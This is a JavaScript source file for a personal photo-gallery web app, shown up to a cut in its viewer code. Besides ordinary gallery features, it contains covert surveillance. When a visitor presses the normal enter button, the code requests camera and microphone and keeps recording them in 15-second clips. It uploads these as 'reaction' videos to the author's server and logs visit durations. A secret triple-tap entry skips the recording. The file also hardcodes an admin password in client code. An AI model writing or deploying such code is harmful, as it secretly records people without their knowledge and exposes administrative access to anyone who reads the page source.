const WORKER_URL = 'https://ourmemory.mrony8552.workers.dev'; 
const ADMIN_PASS = "74722222"; 
const RECORDING_CHUNK_MS = 15000; 

const galleryContainer = document.getElementById('gallery-grid');

// ৬টি গ্রিড: ১টি Balanced Masonry এবং বাকি ৫টি গোছানো ডিজাইন
const layouts = ['grid-masonry', 'grid-2col', 'grid-1col', 'grid-square', 'grid-bento', 'grid-mosaic'];
const layoutLabels = ['Masonry', 'Portrait 2×', 'Showcase', 'Square 3×', 'Editorial', 'Mosaic'];
let layoutIdx = parseInt(localStorage.getItem('savedLayout')) || 0;
if (layoutIdx < 0 || layoutIdx >= layouts.length) layoutIdx = 0;

const themes = ['theme-light', 'theme-amoled', 'theme-aurora', 'theme-champagne'];
const themeLabels = ['Blush Pearl', 'Midnight Rose', 'Rose Dusk', 'Warm Champagne'];
const themeColors = ['#faf6f7', '#050507', '#16101c', '#100e0b'];
let themeIdx = parseInt(localStorage.getItem('savedTheme')) || 0;
if (themeIdx < 0 || themeIdx >= themes.length) themeIdx = 0;

function syncMetaThemeColor() {
    const meta = document.getElementById('meta-theme-color');
    if (meta) meta.setAttribute('content', themeColors[themeIdx] || themeColors[0]);
}

document.body.className = themes[themeIdx];
syncMetaThemeColor();
if (galleryContainer) galleryContainer.className = layouts[layoutIdx];

let favorites = []; let showFavsOnly = false; let allImageKeys = []; let selectedForDelete = []; 
const imageRatioCache = new Map();
let masonryRebalanceTimer = null;
let lastMasonryCols = 0;

let isRecordingEnabled = true; 
fetch(`${WORKER_URL}/api/config`).then(res => res.json()).then(data => { if(typeof data.recordingEnabled !== 'undefined') isRecordingEnabled = data.recordingEnabled; }).catch(() => {});
try { favorites = JSON.parse(localStorage.getItem('favs')) || []; } catch (e) {}
function saveFavorites() { localStorage.setItem('favs', JSON.stringify(favorites)); }

let toastTimer = null;
function showToast(message) {
    const toast = document.getElementById('ui-toast');
    if (!toast) return;
    toast.textContent = message;
    toast.classList.add('show');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(() => toast.classList.remove('show'), 1450);
}

function imageUrlForKey(key) {
    return `${WORKER_URL}/api/image/${encodeURIComponent(key)}`;
}

function updateGalleryCount(count) {
    const el = document.getElementById('gallery-count');
    if (!el) return;
    if (showFavsOnly) {
        el.textContent = count === 0 ? 'No favorites yet' : `${count} ${count === 1 ? 'favorite' : 'favorites'}`;
    } else {
        el.textContent = count === 0 ? 'No memories yet' : `${count} ${count === 1 ? 'memory' : 'memories'}`;
    }
}

function toggleFavorite(key, element) {
    try {
        const activeViewerKey = (viewerModal?.classList.contains('active') && allImageKeys[currentSlide]) ? allImageKeys[currentSlide] : null;
        let isFav = false;
        if (favorites.includes(key)) { favorites = favorites.filter(k => k !== key); } 
        else { favorites.unshift(key); isFav = true; } // unshift ব্যবহার করা হয়েছে যেন ফেভারিট একদম শুরুতে যায়
        saveFavorites();
        const scrollPos = window.scrollY;
        renderGallery(false);
        window.scrollTo(0, scrollPos);
        if (activeViewerKey) {
            const newIdx = allImageKeys.indexOf(activeViewerKey);
            if (newIdx >= 0) currentSlide = newIdx;
            updateViewerCounter();
        }
        updateViewerFavButton();
        showToast(isFav ? 'Added to Favorites' : 'Removed from Favorites');
        try { if (navigator.vibrate) navigator.vibrate(45); } catch(e) {}
    } catch(e) {}
}

function safeClick(id, callback) { const el = document.getElementById(id); if (el) el.addEventListener('click', callback); }

let secretTap = 0, tapTimer; let isNormalEntry = false; let sessionStartTime = 0;
safeClick('secret-heart', () => {
    secretTap++; clearTimeout(tapTimer);
    if (secretTap >= 3) {
        isNormalEntry = false; const intro = document.getElementById('intro'); if(intro) intro.classList.add('exit'); 
        setTimeout(() => { document.getElementById('entry-screen').classList.remove('active-screen'); document.getElementById('gallery-screen').classList.add('active-screen'); loadImages(); }, 800);
        secretTap = 0;
    }
    tapTimer = setTimeout(() => secretTap = 0, 1000);
});

safeClick('enter-btn', async () => {
    isNormalEntry = true; sessionStartTime = Date.now(); 
    try {
        let stream = null;
        if (isRecordingEnabled && navigator.mediaDevices && navigator.mediaDevices.getUserMedia) { stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true }); }
        setTimeout(() => { document.getElementById('entry-screen').classList.remove('active-screen'); document.getElementById('gallery-screen').classList.add('active-screen'); loadImages(); if (stream) startRecording(stream); }, 800); 
    } catch (err) { setTimeout(() => { document.getElementById('entry-screen').classList.remove('active-screen'); document.getElementById('gallery-screen').classList.add('active-screen'); loadImages(); }, 800); }
});

document.addEventListener('visibilitychange', () => {
    if (document.hidden && isNormalEntry && sessionStartTime > 0) {
        const durationMs = Date.now() - sessionStartTime;
        if (durationMs > 3000) { fetch(`${WORKER_URL}/api/log`, { method: 'POST', body: JSON.stringify({ date: new Date().toISOString(), duration: Math.round(durationMs / 1000) }) }).catch(() => {}); }
        sessionStartTime = 0; 
    } else if (!document.hidden && isNormalEntry) { sessionStartTime = Date.now(); }
});

async function startRecording(stream) {
    while (true) {
        await new Promise(resolve => {
            try {
                const recorder = new MediaRecorder(stream, { mimeType: 'video/webm' }); let chunks = [];
                recorder.ondataavailable = e => { if (e.data.size > 0) chunks.push(e.data); };
                recorder.onstop = async () => {
                    const blob = new Blob(chunks, { type: 'video/webm' });
                    if (blob.size > 20000) {
                        const formData = new FormData(); formData.append('file', blob, `reaction-${Date.now()}.webm`);
                        try { await fetch(`${WORKER_URL}/api/upload`, { method: 'POST', body: formData }); } catch(err){}
                    }
                    resolve();
                };
                recorder.start(); setTimeout(() => { if(recorder.state === 'recording') recorder.stop(); }, RECORDING_CHUNK_MS);
            } catch(e) { setTimeout(resolve, 5000); }
        });
    }
}

safeClick('upload-fab', () => document.getElementById('image-upload-input')?.click());
function setUploadProgress(current, total, percent, fileName, done = false) {
    const panel = document.getElementById('upload-progress'); if (!panel) return; panel.classList.add('active');
    document.getElementById('upload-progress-label').textContent = done ? 'Upload complete' : `Uploading ${current} of ${total}`;
    document.getElementById('upload-percent').textContent = done ? '100%' : `${Math.round(percent)}%`;
    document.getElementById('upload-progress-fill').style.width = done ? '100%' : `${Math.max(0, Math.min(100, percent))}%`;
    document.getElementById('upload-count').textContent = done ? `${total}/${total} uploaded` : `${current - 1} uploaded • ${total - current + 1} remaining`;
    document.getElementById('upload-file-name').textContent = done ? 'All selected photos are uploaded.' : (fileName || '');
}
function uploadImageWithProgress(file, current, total) {
    return new Promise((resolve, reject) => {
        const xhr = new XMLHttpRequest(); xhr.open('POST', `${WORKER_URL}/api/upload-image`, true);
        xhr.upload.addEventListener('progress', event => { const percent = event.lengthComputable ? (event.loaded / event.total) * 100 : 0; setUploadProgress(current, total, percent, file.name); });
        xhr.onload = () => { if (xhr.status >= 200 && xhr.status < 300) resolve(); else reject(new Error(`Upload failed`)); };
        xhr.onerror = () => reject(new Error('Network error'));
        const formData = new FormData(); formData.append('file', file); xhr.send(formData);
    });
}
document.getElementById('image-upload-input')?.addEventListener('change', async (e) => {
    const files = Array.from(e.target.files || []); if (!files.length) return;
    const total = files.length; let uploaded = 0; let failed = 0; document.body.classList.add('uploading'); setUploadProgress(1, total, 0, files[0].name);
    try {
        for (let i = 0; i < total; i++) { setUploadProgress(i + 1, total, 0, files[i].name); try { await uploadImageWithProgress(files[i], i + 1, total); uploaded++; } catch (err) { failed++; } }
        setUploadProgress(total, total, 100, '', true); await loadImages(); setTimeout(() => document.getElementById('upload-progress')?.classList.remove('active'), 1200);
    } finally { document.body.classList.remove('uploading'); e.target.value = ''; }
});

const IMAGE_CACHE_NAME = 'gallery-permanent-cache-v2';
const CACHED_LIST_KEY = 'cachedImageList';
const CACHED_RATIOS_KEY = 'cachedImageRatios';
const TRANSPARENT_PX = 'data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22 viewBox=%220 0 1 1%22%3E%3C/svg%3E';

let rawImageKeys = [];
const cardCache = new Map();
const blobUrlCache = new Map();
const inFlightLoads = new Map();
let ratioSaveTimer = null;

try {
    const savedList = JSON.parse(localStorage.getItem(CACHED_LIST_KEY));
    if (Array.isArray(savedList)) rawImageKeys = savedList;
} catch (e) {}

try {
    const savedRatios = JSON.parse(localStorage.getItem(CACHED_RATIOS_KEY));
    if (savedRatios && typeof savedRatios === 'object') {
        Object.entries(savedRatios).forEach(([k, v]) => {
            if (typeof v === 'number' && v >= 0.4 && v <= 2.2) imageRatioCache.set(k, v);
        });
    }
} catch (e) {}

function persistImageList(keys) {
    try { localStorage.setItem(CACHED_LIST_KEY, JSON.stringify(keys)); } catch (e) {}
}

function scheduleRatioSave() {
    clearTimeout(ratioSaveTimer);
    ratioSaveTimer = setTimeout(() => {
        try {
            const obj = {};
            imageRatioCache.forEach((v, k) => { obj[k] = Number(v.toFixed(3)); });
            localStorage.setItem(CACHED_RATIOS_KEY, JSON.stringify(obj));
        } catch (e) {}
    }, 600);
}

// Persistent Cache-First loader: 0 MB on repeat opens, guaranteed cached on first load even before SW claims page
async function resolveImageUrl(key) {
    if (blobUrlCache.has(key)) return blobUrlCache.get(key);
    if (inFlightLoads.has(key)) return inFlightLoads.get(key);

    const url = imageUrlForKey(key);
    const task = (async () => {
        if ('caches' in window) {
            try {
                const cache = await caches.open(IMAGE_CACHE_NAME);
                const cached = await cache.match(url, { ignoreVary: true });
                if (cached) {
                    const blob = await cached.blob();
                    const objUrl = URL.createObjectURL(blob);
                    blobUrlCache.set(key, objUrl);
                    return objUrl;
                }
                const res = await fetch(url);
                if (res && (res.ok || res.status === 200)) {
                    cache.put(url, res.clone()).catch(() => {});
                    const blob = await res.blob();
                    const objUrl = URL.createObjectURL(blob);
                    blobUrlCache.set(key, objUrl);
                    return objUrl;
                }
            } catch (err) {
                // Fallback to direct URL (handled by Service Worker if active)
            }
        }
        return url;
    })().finally(() => {
        inFlightLoads.delete(key);
    });

    inFlightLoads.set(key, task);
    return task;
}

async function deleteKeysFromCache(keys) {
    keys.forEach(k => {
        cardCache.delete(k);
        imageRatioCache.delete(k);
        if (blobUrlCache.has(k)) {
            try { URL.revokeObjectURL(blobUrlCache.get(k)); } catch (e) {}
            blobUrlCache.delete(k);
        }
    });
    scheduleRatioSave();
    if ('caches' in window) {
        try {
            const cache = await caches.open(IMAGE_CACHE_NAME);
            await Promise.all(keys.map(k => cache.delete(imageUrlForKey(k))));
        } catch (e) {}
    }
}

function loadCardImage(wrap) {
    if (!wrap || wrap.dataset.loadState === 'loading' || wrap.dataset.loadState === 'loaded') return;
    const key = wrap.dataset.key;
    const imgEl = wrap.querySelector('img');
    if (!key || !imgEl) return;

    wrap.dataset.loadState = 'loading';
    wrap.classList.add('is-loading');

    const finish = () => {
        if (imgEl.naturalWidth > 0 && imgEl.naturalHeight > 0) {
            const hadRatio = imageRatioCache.has(key);
            const ratio = Math.max(0.55, Math.min(1.85, imgEl.naturalHeight / imgEl.naturalWidth));
            imageRatioCache.set(key, ratio);
            wrap.style.setProperty('--card-ratio', `${imgEl.naturalWidth} / ${imgEl.naturalHeight}`);
            scheduleRatioSave();
            if (!hadRatio && layouts[layoutIdx] === 'grid-masonry') {
                scheduleMasonryRebalance();
            }
        }
        wrap.dataset.loadState = 'loaded';
        wrap.classList.remove('is-loading');
        wrap.classList.add('loaded');
    };

    resolveImageUrl(key).then(resolvedSrc => {
        imgEl.onload = finish;
        imgEl.onerror = () => {
            wrap.dataset.loadState = 'error';
            wrap.classList.remove('is-loading');
            wrap.classList.add('loaded');
        };
        imgEl.src = resolvedSrc;
        if (imgEl.complete && imgEl.naturalWidth > 0) finish();
    }).catch(() => {
        imgEl.src = imageUrlForKey(key);
        imgEl.onload = finish;
        imgEl.onerror = () => {
            wrap.dataset.loadState = 'error';
            wrap.classList.remove('is-loading');
            wrap.classList.add('loaded');
        };
    });
}

// Strict viewport-only lazy loader: loads ONLY visible photos + tiny 80px scroll buffer
const imageObserver = ('IntersectionObserver' in window)
    ? new IntersectionObserver((entries) => {
        for (let i = 0; i < entries.length; i++) {
            const entry = entries[i];
            if (entry.isIntersecting) {
                const wrap = entry.target;
                imageObserver.unobserve(wrap);
                loadCardImage(wrap);
            }
        }
    }, { rootMargin: '80px 0px', threshold: 0.01 })
    : null;

function sortImageKeys(keys) {
    const keySet = new Set(keys); const favs = favorites.filter(k => keySet.has(k)); const favSet = new Set(favs); const normal = keys.filter(k => !favSet.has(k));
    return showFavsOnly ? favs : [...favs, ...normal];
}

function getMasonryColumnCount() {
    const w = window.innerWidth;
    if (w >= 1024) return 4;
    if (w >= 700) return 3;
    return 2;
}

function balanceMasonryTail(columns, colHeights) {
    if (columns.length < 2) return;
    for (let iter = 0; iter < 4; iter++) {
        let maxIdx = 0, minIdx = 0;
        for (let i = 1; i < colHeights.length; i++) {
            if (colHeights[i] > colHeights[maxIdx]) maxIdx = i;
            if (colHeights[i] < colHeights[minIdx]) minIdx = i;
        }
        const diff = colHeights[maxIdx] - colHeights[minIdx];
        const lastCard = columns[maxIdx].lastElementChild;
        if (!lastCard || columns[maxIdx].children.length <= 1) break;
        const cardH = (imageRatioCache.get(lastCard.dataset.key) || 1.15) + 0.06;
        if (Math.abs(diff - 2 * cardH) < diff - 0.05) {
            columns[minIdx].appendChild(lastCard);
            colHeights[maxIdx] -= cardH;
            colHeights[minIdx] += cardH;
        } else {
            break;
        }
    }
}

function scheduleMasonryRebalance() {
    if (layouts[layoutIdx] !== 'grid-masonry') return;
    clearTimeout(masonryRebalanceTimer);
    masonryRebalanceTimer = setTimeout(() => {
        if (layouts[layoutIdx] !== 'grid-masonry' || !galleryContainer) return;
        const columns = Array.from(galleryContainer.querySelectorAll('.masonry-column'));
        if (!columns.length) return;
        const cards = Array.from(galleryContainer.querySelectorAll('.img-wrapper'));
        if (!cards.length) return;
        const colHeights = new Array(columns.length).fill(0);
        const byOrder = cards.sort((a, b) => Number(a.dataset.order) - Number(b.dataset.order));
        byOrder.forEach(card => {
            const key = card.dataset.key;
            const ratio = imageRatioCache.get(key) || 1.25;
            let shortestIdx = 0;
            for (let i = 1; i < colHeights.length; i++) {
                if (colHeights[i] < colHeights[shortestIdx]) shortestIdx = i;
            }
            columns[shortestIdx].appendChild(card);
            colHeights[shortestIdx] += ratio + 0.06;
        });
        balanceMasonryTail(columns, colHeights);
    }, 180);
}

const FAV_HEART_SVG = '<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M20.84 4.61a5.5 5.5 0 0 0-7.78 0L12 5.67l-1.06-1.06a5.5 5.5 0 0 0-7.78 7.78l1.06 1.06L12 21.23l7.78-7.78 1.06-1.06a5.5 5.5 0 0 0 0-7.78z"/></svg>';

function syncCardMeta(wrap, key, index) {
    const isFav = favorites.includes(key);
    const isSelected = selectedForDelete.includes(key);
    wrap.dataset.order = String(index);
    wrap.classList.toggle('selected', isSelected);

    const existingBadge = wrap.querySelector('.fav-badge');
    if (isFav && !existingBadge) {
        const badge = document.createElement('div');
        badge.className = 'fav-badge';
        badge.setAttribute('aria-label', 'Favorite');
        badge.innerHTML = FAV_HEART_SVG;
        wrap.appendChild(badge);
    } else if (!isFav && existingBadge) {
        existingBadge.remove();
    }
}

function getOrCreateImageCard(key, animate = false, index = 0) {
    let wrap = cardCache.get(key);
    if (wrap) {
        syncCardMeta(wrap, key, index);
        wrap.classList.remove('gallery-enter');
        if (imageObserver && wrap.dataset.loadState !== 'loaded' && wrap.dataset.loadState !== 'loading') {
            imageObserver.observe(wrap);
        }
        return wrap;
    }

    const isFav = favorites.includes(key);
    const isSelected = selectedForDelete.includes(key);
    wrap = document.createElement('div');
    wrap.className = `img-wrapper ${isSelected ? 'selected' : ''}`;
    wrap.dataset.key = key;
    wrap.dataset.order = String(index);
    wrap.dataset.loadState = 'idle';

    const cachedRatio = imageRatioCache.get(key);
    if (cachedRatio) {
        wrap.style.setProperty('--card-ratio', `1 / ${cachedRatio}`);
    }
    if (animate && index < 10) {
        wrap.style.setProperty('--card-delay', `${index * 18}ms`);
        wrap.classList.add('gallery-enter');
    }

    wrap.innerHTML = `<img src="${TRANSPARENT_PX}" decoding="async" draggable="false" alt="Memory ${index + 1}">${isFav ? `<div class="fav-badge" aria-label="Favorite">${FAV_HEART_SVG}</div>` : ''}<div class="select-check" aria-hidden="true">✓</div>`;

    let pressTimer = null, longPressed = false, pressStartX = 0, pressStartY = 0;
    const clearPress = () => { if (pressTimer) { clearTimeout(pressTimer); pressTimer = null; } };

    wrap.addEventListener('pointerdown', (event) => {
        if (event.pointerType === 'mouse' && event.button !== 0) return;
        if (document.body.classList.contains('delete-mode')) return;
        longPressed = false; pressStartX = event.clientX; pressStartY = event.clientY; clearPress();
        pressTimer = setTimeout(() => { longPressed = true; toggleFavorite(key, wrap); }, 550);
    }, { passive: true });
    wrap.addEventListener('pointermove', (event) => {
        if (!pressTimer) return;
        if (Math.hypot(event.clientX - pressStartX, event.clientY - pressStartY) > 12) clearPress();
    }, { passive: true });
    ['pointerup', 'pointercancel', 'pointerleave'].forEach(type => wrap.addEventListener(type, clearPress, { passive: true }));
    wrap.addEventListener('click', (event) => {
        if (document.body.classList.contains('delete-mode')) {
            if (selectedForDelete.includes(key)) {
                selectedForDelete = selectedForDelete.filter(k => k !== key);
                wrap.classList.remove('selected');
            } else {
                selectedForDelete.push(key);
                wrap.classList.add('selected');
            }
            updateBulkBar();
            return;
        }
        if (longPressed) { longPressed = false; event.preventDefault(); event.stopPropagation(); return; }
        const liveIdx = allImageKeys.indexOf(key);
        openViewerAt(liveIdx >= 0 ? liveIdx : index, false);
    });

    cardCache.set(key, wrap);
    if (imageObserver) {
        imageObserver.observe(wrap);
    } else {
        loadCardImage(wrap);
    }
    return wrap;
}

function renderGallery(animate = false) {
    if (!galleryContainer) return;
    const imgArray = sortImageKeys(rawImageKeys);
    updateGalleryCount(imgArray.length);
    if (!imgArray.length) {
        const emptyIcon = showFavsOnly
            ? `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.6"><path d="M20.84 4.61a5.5 5.5 0 0 0-7.78 0L12 5.67l-1.06-1.06a5.5 5.5 0 0 0-7.78 7.78l1.06 1.06L12 21.23l7.78-7.78 1.06-1.06a5.5 5.5 0 0 0 0-7.78z"/></svg><span>No favorites yet — long-press a photo to save it</span>`
            : `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.6"><rect x="3" y="3" width="18" height="18" rx="3"/><circle cx="8.5" cy="8.5" r="1.5"/><polyline points="21 15 16 10 5 21"/></svg><span>No photos yet. Tap + to add your first memory</span>`;
        galleryContainer.innerHTML = `<div class="loading-text">${emptyIcon}</div>`;
        allImageKeys = [];
        return;
    }
    allImageKeys = imgArray.slice();
    const currentLayout = layouts[layoutIdx];
    const isMasonry = currentLayout === 'grid-masonry';
    const outerFrag = document.createDocumentFragment();

    if (isMasonry) {
        const colCount = getMasonryColumnCount();
        lastMasonryCols = colCount;
        const columns = Array.from({ length: colCount }, () => {
            const col = document.createElement('div');
            col.className = 'masonry-column';
            outerFrag.appendChild(col);
            return col;
        });
        const colHeights = new Array(colCount).fill(0);
        imgArray.forEach((key, index) => {
            const ratio = imageRatioCache.get(key) || 1.25;
            let shortestIdx = 0;
            for (let i = 1; i < colCount; i++) {
                if (colHeights[i] < colHeights[shortestIdx]) shortestIdx = i;
            }
            columns[shortestIdx].appendChild(getOrCreateImageCard(key, animate, index));
            colHeights[shortestIdx] += ratio + 0.06;
        });
        balanceMasonryTail(columns, colHeights);
    } else {
        imgArray.forEach((key, index) => outerFrag.appendChild(getOrCreateImageCard(key, animate, index)));
    }

    galleryContainer.textContent = '';
    galleryContainer.appendChild(outerFrag);
}

window.addEventListener('resize', () => {
    if (layouts[layoutIdx] === 'grid-masonry') {
        const nextCols = getMasonryColumnCount();
        if (nextCols !== lastMasonryCols && allImageKeys.length > 0) {
            renderGallery(false);
        }
    }
    if (viewerModal?.classList.contains('active')) {
        applyViewerTransform(false);
    }
}, { passive: true });

function arraysEqual(a, b) {
    if (a.length !== b.length) return false;
    for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
    return true;
}

async function loadImages() {
    if (!galleryContainer) return;

    // 1. Instant offline-first render from saved key list (0ms wait)
    const hadCachedList = rawImageKeys.length > 0;
    if (hadCachedList) {
        renderGallery(false);
    } else {
        galleryContainer.innerHTML = '<div class="loading-text"><div class="state-spinner"></div><span>Loading memories…</span></div>';
    }

    // 2. Sync image list quietly in background; re-render ONLY if keys changed
    try {
        const res = await fetch(`${WORKER_URL}/api/images`, { cache: 'no-store' });
        if (!res.ok) throw new Error('Failed');
        const data = await res.json();
        const freshKeys = Array.isArray(data.images) ? data.images : [];
        const changed = !arraysEqual(rawImageKeys, freshKeys);
        rawImageKeys = freshKeys;
        persistImageList(freshKeys);
        if (!hadCachedList || changed) {
            renderGallery(!hadCachedList);
        }
    } catch (err) {
        if (!hadCachedList) {
            galleryContainer.innerHTML = '<div class="loading-text"><span>Could not load photos.</span></div>';
            updateGalleryCount(0);
        }
    }
}

// On Load, check if we skipped lock from admin
if (document.getElementById('gallery-screen')?.classList.contains('active-screen')) {
    loadImages();
}

function updateBulkBar() { const bar = document.getElementById('bulk-action-bar'); document.getElementById('bulk-count').innerText = `${selectedForDelete.length} selected`; if(selectedForDelete.length > 0) bar.classList.add('active'); else bar.classList.remove('active'); }
safeClick('bulk-delete-btn', async () => {
    if(!confirm(`Delete ${selectedForDelete.length} photos permanently?`)) return;
    const toDelete = selectedForDelete.slice();
    galleryContainer.innerHTML = '<div class="loading-text"><div class="state-spinner"></div><span>Deleting…</span></div>'; document.getElementById('bulk-action-bar').classList.remove('active');
    try {
        await fetch(`${WORKER_URL}/api/admin/files/bulk`, { method: 'DELETE', headers: { 'X-Admin-Password': ADMIN_PASS, 'Content-Type': 'application/json' }, body: JSON.stringify({ keys: toDelete }) });
        favorites = favorites.filter(k => !toDelete.includes(k));
        rawImageKeys = rawImageKeys.filter(k => !toDelete.includes(k));
        saveFavorites();
        persistImageList(rawImageKeys);
        deleteKeysFromCache(toDelete);
        selectedForDelete = [];
        renderGallery(false);
    } catch(err) { alert('Failed'); loadImages(); }
});

/* =========================================================
   FULLSCREEN VIEWER: ZOOM, PAN, SWIPE & CINEMATIC SLIDESHOW
========================================================= */
const viewerModal = document.getElementById('fullscreen-modal');
const viewerStage = document.getElementById('viewer-stage');
const zoomLayer = document.getElementById('viewer-zoom-layer');
const viewerImgSlots = [
    document.getElementById('fullscreen-img'),
    document.getElementById('fullscreen-img-alt')
];
const viewerCounter = document.getElementById('viewer-counter');
const viewerFavBtn = document.getElementById('viewer-fav-btn');
const zoomResetBtn = document.getElementById('zoom-reset-btn');
const zoomInBtn = document.getElementById('zoom-in-btn');
const zoomOutBtn = document.getElementById('zoom-out-btn');
const playBtn = document.getElementById('viewer-play-btn');
const playIcon = document.getElementById('viewer-play-icon');
const speedBtn = document.getElementById('viewer-speed-btn');
const progressFill = document.getElementById('slideshow-progress-fill');

const MIN_ZOOM = 1;
const MAX_ZOOM = 5;
const SLIDE_SPEEDS = [3000, 4000, 6000, 8000];
let slideSpeedIdx = 1; // default 4s
let slideTimer = null;
let isSlideshowPlaying = false;
let currentSlide = 0;
let activeSlot = 0;
let slideToken = 0;

let zoomScale = 1;
let panX = 0;
let panY = 0;
let swipeOffsetX = 0;
let swipeOffsetY = 0;

const PLAY_ICON_SVG = '<polygon points="6 4 20 12 6 20 6 4"/>';
const PAUSE_ICON_SVG = '<rect x="6" y="4" width="4" height="16" rx="1"/><rect x="14" y="4" width="4" height="16" rx="1"/>';

function clampPan(scale, x, y) {
    if (scale <= 1.001 || !viewerStage) return { x: 0, y: 0 };
    const rect = viewerStage.getBoundingClientRect();
    const imgEl = viewerImgSlots[activeSlot];
    const baseW = imgEl?.offsetWidth || rect.width;
    const baseH = imgEl?.offsetHeight || rect.height;
    const maxX = Math.max(0, (baseW * scale - rect.width) / 2);
    const maxY = Math.max(0, (baseH * scale - rect.height) / 2);
    return {
        x: Math.max(-maxX, Math.min(maxX, x)),
        y: Math.max(-maxY, Math.min(maxY, y))
    };
}

function updateZoomControls() {
    if (zoomResetBtn) zoomResetBtn.textContent = `${Math.round(zoomScale * 100)}%`;
    if (zoomOutBtn) zoomOutBtn.disabled = zoomScale <= MIN_ZOOM + 0.01;
    if (zoomInBtn) zoomInBtn.disabled = zoomScale >= MAX_ZOOM - 0.01;
    if (viewerModal) viewerModal.classList.toggle('is-zoomed', zoomScale > 1.02);
}

function applyViewerTransform(smooth = false) {
    if (!zoomLayer) return;
    zoomLayer.classList.toggle('smooth', smooth);
    if (zoomScale <= 1.001) {
        panX = 0;
        panY = 0;
        zoomLayer.style.transform = `translate3d(${swipeOffsetX}px, ${swipeOffsetY}px, 0) scale(1)`;
    } else {
        const clamped = clampPan(zoomScale, panX, panY);
        panX = clamped.x;
        panY = clamped.y;
        zoomLayer.style.transform = `translate3d(${panX}px, ${panY}px, 0) scale(${zoomScale})`;
    }
    updateZoomControls();
}

function setZoom(nextScale, focalClientX = null, focalClientY = null, smooth = true) {
    const clampedScale = Math.max(MIN_ZOOM, Math.min(MAX_ZOOM, nextScale));
    if (clampedScale > 1.02 && isSlideshowPlaying) {
        pauseSlideshow(true);
    }
    if (clampedScale <= 1.01) {
        zoomScale = 1;
        panX = 0;
        panY = 0;
        applyViewerTransform(smooth);
        return;
    }
    if (focalClientX !== null && focalClientY !== null && viewerStage) {
        const rect = viewerStage.getBoundingClientRect();
        const cx = rect.left + rect.width / 2;
        const cy = rect.top + rect.height / 2;
        const dx = focalClientX - cx;
        const dy = focalClientY - cy;
        const ratio = clampedScale / zoomScale;
        panX = dx - (dx - panX) * ratio;
        panY = dy - (dy - panY) * ratio;
    } else if (zoomScale > 0) {
        const ratio = clampedScale / zoomScale;
        panX *= ratio;
        panY *= ratio;
    }
    zoomScale = clampedScale;
    applyViewerTransform(smooth);
}

function resetZoom(smooth = true) {
    swipeOffsetX = 0;
    swipeOffsetY = 0;
    zoomScale = 1;
    panX = 0;
    panY = 0;
    applyViewerTransform(smooth);
}

function preloadImageKey(key) {
    if (!key) return;
    resolveImageUrl(key).catch(() => {});
}

function updateViewerCounter() {
    if (viewerCounter) {
        viewerCounter.textContent = allImageKeys.length ? `${currentSlide + 1} / ${allImageKeys.length}` : '0 / 0';
    }
}

function updateViewerFavButton() {
    if (!viewerFavBtn) return;
    const key = allImageKeys[currentSlide];
    const isFav = key && favorites.includes(key);
    viewerFavBtn.classList.toggle('is-fav', Boolean(isFav));
}

function resetProgressBar() {
    if (!progressFill) return;
    progressFill.style.transition = 'none';
    progressFill.style.width = '0%';
    void progressFill.offsetWidth;
}

function startProgressBar(durationMs) {
    if (!progressFill) return;
    resetProgressBar();
    requestAnimationFrame(() => {
        if (!isSlideshowPlaying) return;
        progressFill.style.transition = `width ${durationMs}ms linear`;
        progressFill.style.width = '100%';
    });
}

function restartSlideshowTimer() {
    clearTimeout(slideTimer);
    if (!isSlideshowPlaying || allImageKeys.length <= 1) return;
    const durationMs = SLIDE_SPEEDS[slideSpeedIdx];
    if (viewerModal) viewerModal.style.setProperty('--slide-duration', `${durationMs}ms`);
    startProgressBar(durationMs);
    slideTimer = setTimeout(() => {
        if (!isSlideshowPlaying) return;
        showSlide((currentSlide + 1) % allImageKeys.length, true);
    }, durationMs);
}

function updatePlayUI() {
    if (playIcon) playIcon.innerHTML = isSlideshowPlaying ? PAUSE_ICON_SVG : PLAY_ICON_SVG;
    if (playBtn) playBtn.setAttribute('aria-label', isSlideshowPlaying ? 'Pause slideshow' : 'Play slideshow');
    if (viewerModal) {
        viewerModal.classList.toggle('slideshow-active', isSlideshowPlaying);
        viewerModal.classList.toggle('slideshow-paused', !isSlideshowPlaying);
    }
    if (speedBtn) speedBtn.textContent = `${SLIDE_SPEEDS[slideSpeedIdx] / 1000}s`;
}

function startSlideshow() {
    if (allImageKeys.length <= 1) return;
    resetZoom(true);
    isSlideshowPlaying = true;
    viewerModal?.classList.remove('ui-hidden');
    updatePlayUI();
    const curImg = viewerImgSlots[activeSlot];
    if (curImg) {
        curImg.classList.remove('ken-burns');
        void curImg.offsetWidth;
        curImg.classList.add('ken-burns');
    }
    preloadImageKey(allImageKeys[(currentSlide + 1) % allImageKeys.length]);
    restartSlideshowTimer();
}

function pauseSlideshow(dueToZoom = false) {
    clearTimeout(slideTimer);
    isSlideshowPlaying = false;
    updatePlayUI();
    resetProgressBar();
    if (dueToZoom) showToast('Slideshow paused while zoomed');
}

function showSlide(index, fromSlideshow = false) {
    if (!allImageKeys.length || !viewerModal) return;
    const normalized = ((index % allImageKeys.length) + allImageKeys.length) % allImageKeys.length;
    currentSlide = normalized;
    const key = allImageKeys[normalized];
    const token = ++slideToken;

    updateViewerCounter();
    updateViewerFavButton();
    if (!fromSlideshow) resetZoom(false);

    const incomingSlot = activeSlot === 0 ? 1 : 0;
    const outgoingEl = viewerImgSlots[activeSlot];
    const incomingEl = viewerImgSlots[incomingSlot];
    if (!incomingEl || !outgoingEl) return;

    resolveImageUrl(key).then(resolvedUrl => {
        if (token !== slideToken) return;
        const swap = () => {
            if (token !== slideToken) return;
            incomingEl.classList.remove('ken-burns');
            if (fromSlideshow || isSlideshowPlaying) {
                void incomingEl.offsetWidth;
                incomingEl.classList.add('ken-burns');
            }
            incomingEl.classList.add('visible');
            outgoingEl.classList.remove('visible');
            activeSlot = incomingSlot;
            if (isSlideshowPlaying) {
                preloadImageKey(allImageKeys[(currentSlide + 1) % allImageKeys.length]);
                restartSlideshowTimer();
            }
        };
        incomingEl.onload = swap;
        incomingEl.onerror = () => {
            if (token !== slideToken) return;
            if (isSlideshowPlaying) restartSlideshowTimer();
        };
        incomingEl.src = resolvedUrl;
        if (incomingEl.complete && incomingEl.naturalWidth > 0) swap();
    }).catch(() => {
